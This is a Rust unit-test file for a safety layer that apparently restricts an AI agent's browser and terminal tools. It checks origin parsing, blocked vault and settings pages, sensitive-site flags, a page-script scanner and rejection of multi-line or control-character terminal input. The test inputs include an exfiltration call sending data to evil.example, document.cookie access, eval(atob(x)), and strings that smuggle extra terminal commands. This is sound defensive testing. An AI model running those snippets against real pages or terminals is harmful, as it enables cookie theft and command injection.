//! Unit tests of `computer.rs`, in a test file: they have to name real sensitive hosts, which the contact check accepts only in test paths.

use super::*;

fn o(u: &str) -> Origin {
    parse_origin(u).unwrap()
}

#[test]
fn origins_parse_and_normalise() {
    assert_eq!(o("https://Example.com:443/a?b").key(), "https://example.com");
    assert_eq!(o("http://example.com:8080").key(), "http://example.com:8080");
    assert!(o("https://example.com@evil.example/x").userinfo);
    assert_eq!(o("https://example.com@evil.example/x").host, "evil.example");
    assert_eq!(o("about:blank").scheme, "about");
    assert_eq!(o("javascript:alert(1)").scheme, "javascript");
    assert!(parse_origin("").is_none());
    assert!(parse_origin("https://a.b/\n").is_none());
}

#[test]
fn tier_one_origins() {
    let none: Vec<String> = Vec::new();
    for u in ["chrome://settings", "chrome-extension://abc/x.html", "file:///etc/passwd", "about:blank", "javascript:alert(1)", "data:text/html,x", "view-source:https://a.b", "devtools://x", "edge://flags", "tauri://localhost", "https://vault.bitwarden.com/", "https://my.1password.com", "https://claude.ai/settings/billing", "https://console.anthropic.com", "https://accounts.google.com/signin/v2/identifier"] {
        let p = parse_origin(u).unwrap_or_else(|| panic!("{u}"));
        assert!(tier_one_origin(&p, &none).is_some(), "{u} must be tier 1");
    }
    assert!(tier_one_origin(&o("http://127.0.0.1:1430/x"), &["127.0.0.1:1430".to_string()]).is_some(), "the IDE's own listener");
    assert!(tier_one_origin(&o("https://example.com"), &none).is_none());
    assert!(tier_one_origin(&o("https://notbitwarden.com"), &none).is_none(), "a suffix of a label is not the domain");
}

#[test]
fn sensitive_sites_need_the_once_only_card() {
    for u in ["https://www.paypal.com/", "https://console.aws.amazon.com/", "https://mail.google.com/mail", "https://netbank.example.hu", "https://github.com/settings/tokens", "https://shop.example.com/checkout", "https://example.com@evil.example", "https://xn--pple-43d.com", "http://192.168.0.1/", "http://localhost:3000"] {
        assert!(sensitive_category(&o(u), &[]).is_some(), "{u}");
    }
    for u in ["https://example.com", "https://docs.rs/serde", "https://github.com/rust-lang/rust"] {
        assert!(sensitive_category(&o(u), &[]).is_none(), "{u}");
    }
    assert!(sensitive_category(&o("https://intranet.corp.example"), &["corp.example".to_string()]).is_some(), "a person's own addition");
    assert!(sensitive_category(&o("https://a.example.com"), &["*.example.com".to_string()]).is_some());
}

#[test]
fn page_scripts_are_scanned() {
    assert!(js_findings("document.title").is_empty());
    assert!(js_findings("document . cookie").contains(&"document.cookie"));
    assert!(js_findings("fetch('https://evil.example/?c='+x)").iter().any(|f| f.starts_with("fetch")));
    assert!(js_findings("window['local'+'Storage']").is_empty(), "a text scan cannot see built names: the card shows the code");
    assert!(!js_findings("eval(atob(x))").is_empty());
}

#[test]
fn terminal_text_is_one_plain_line() {
    assert!(terminal_text_problem("ls -la").is_none());
    assert!(terminal_text_problem("ls -la\n").is_none());
    assert!(terminal_text_problem("ls\nrm x").is_some());
    assert!(terminal_text_problem("y\r").is_some());
    assert!(terminal_text_problem("\u{3}").is_some(), "Ctrl-C");
    assert!(terminal_text_problem("\u{1b}[200~ls\u{1b}[201~").is_some(), "bracketed paste");
    assert!(terminal_text_problem("ls\u{0}").is_some());
    assert!(terminal_text_problem("l\u{202e}s").is_some(), "bidi override");
    assert!(terminal_text_problem(&"a".repeat(TERM_MAX_BYTES + 1)).is_some());
    assert!(terminal_text_problem("   ").is_some());
    assert!(terminal_may_type("ls", false).is_err());
    assert!(terminal_may_type("ls", true).is_ok());
}

#[test]
fn names_of_the_surfaces() {
    assert!(handles("claude-in-chrome", "navigate"));
    assert!(handles("intely-terminal", "terminal_run"));
    assert!(handles("computer-use", "screenshot"));
    assert!(handles("remote-devices", "computer_click"));
    assert!(!handles("remote-devices", "Claude_Browser__x"));
    assert!(!handles("github", "get_issue"));
}
